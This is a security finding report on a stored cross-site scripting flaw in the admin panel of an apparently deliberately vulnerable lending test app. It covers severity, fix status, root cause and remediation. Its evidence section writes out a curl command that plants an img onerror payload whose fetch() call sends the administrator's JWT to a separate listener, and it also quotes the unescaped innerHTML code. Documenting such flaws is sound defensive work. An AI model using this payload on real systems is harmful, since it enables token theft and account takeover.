# V-13 — Stored XSS in Admin Panel

| Field | Value |
|---|---|
| **Severity** | High |
| **CVSS 3.1** | 7.6 High (`AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N`) |
| **CWE** | CWE-79 — Cross-Site Scripting |
| **Endpoint** | `POST /api/v1/admin/merchants/:id/memos` (source) / `GET /api/v1/admin/panel` (sink) |
| **Component** | `target-app/src/admin/routes.js` |
| **Status** | Fixed on `main`. See [Status](#status). |

## Status

**Branch `main`:** fixed and retested. Memos are rendered with `textContent`. The page has no inline script or style, and its CSP only allows files from the same origin.

- **Code:** [`target-app/src/admin/panel/panel.js`](../../../lendstack/target-app/src/admin/panel/panel.js), [`target-app/src/admin/routes.js`](../../../lendstack/target-app/src/admin/routes.js)
- **Tests** in [`target-app/test/webapp.test.js`](../../../lendstack/target-app/test/webapp.test.js): "V-13: a memo with markup is stored as typed and shown as plain text"; "V-13: the panel page has a strict CSP and no inline script or style"

**Branch `vulnerable`:** still open. That branch keeps the code this finding describes. It needs migration 005, which creates the memo table.

The rest of this page describes the original code.

## Summary
The admin panel renders merchant memos using `innerHTML` without escaping. An attacker can plant a malicious payload in a memo. When an administrator views the panel, the payload executes, allowing the attacker to exfiltrate the administrator's JWT.

## Evidence
1. Plant the payload:
   curl -s -X POST localhost:3000/api/v1/admin/merchants/acme/memos -H "Authorization: Bearer $TOKEN_A" -H 'content-type: application/json' -d '{"content":"<img src=x onerror=\"fetch(\"http://localhost:4000/xss?t=\"+encodeURIComponent(document.getElementById(\"token\").value))\">"}' | jq .

2. Trigger: Admin visits /api/v1/admin/panel, enters their token, and clicks "Load Memos".

3. Exfiltration: The server receives the admin's token in the mock-llm logs:
   mock-llm-1 | GET /xss?t=eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...

## Root Cause
The admin/routes.js file renders the memo list client-side using innerHTML:
document.getElementById('memos').innerHTML = data.memos.map(m =>
  '<div class="memo"><strong>' + m.merchant_id + '</strong><p>' + m.content + '</p></div>'
).join('');
The memo content is untrusted and rendered as HTML. (Note: script tags don't execute via innerHTML, which is why img onerror is used).

## Fix
Use textContent instead of innerHTML (or a framework like React that escapes by default). If HTML is required, sanitize with DOMPurify. Additionally, add a strict Content Security Policy (CSP) header to block inline event handlers.
